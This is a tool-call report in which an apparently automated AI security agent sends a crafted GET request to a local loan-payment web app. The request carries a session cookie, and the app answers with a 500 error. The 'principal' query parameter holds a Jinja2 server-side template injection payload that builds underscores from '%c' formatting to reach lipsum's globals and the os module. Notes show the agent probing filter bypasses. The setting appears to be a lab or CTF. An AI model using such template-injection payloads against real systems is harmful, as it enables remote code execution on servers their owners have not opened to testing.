# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: lipsum_globals_dict
- **Call ID**: 3JDTYVfdKTZXX75JiUU4ZU8DKuF

## Parameters

Parameter generation took **14.09s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "lipsum_globals_dict",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%set u='%c'%95%}{%print(lipsum%(u~u~'globals'~u~u)%('os'))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~5s; if 500 then lipsum does not support % mod operator (expected, not a string/dict); if 200 with 'os' substring then % format chain works for attribute-like access; if 400 non-numeric output printed"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set u='%c'%95%}{%print(lipsum%(u~u~'globals'~u~u)%('os'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (405 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25print%28lipsum%25%28u~u~%27globals%27~u~u%29%25%28%27os%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 230ns, connect: 190.523µs, server: 6.015424ms, total: 6.561486ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-387393913.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 06:32:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
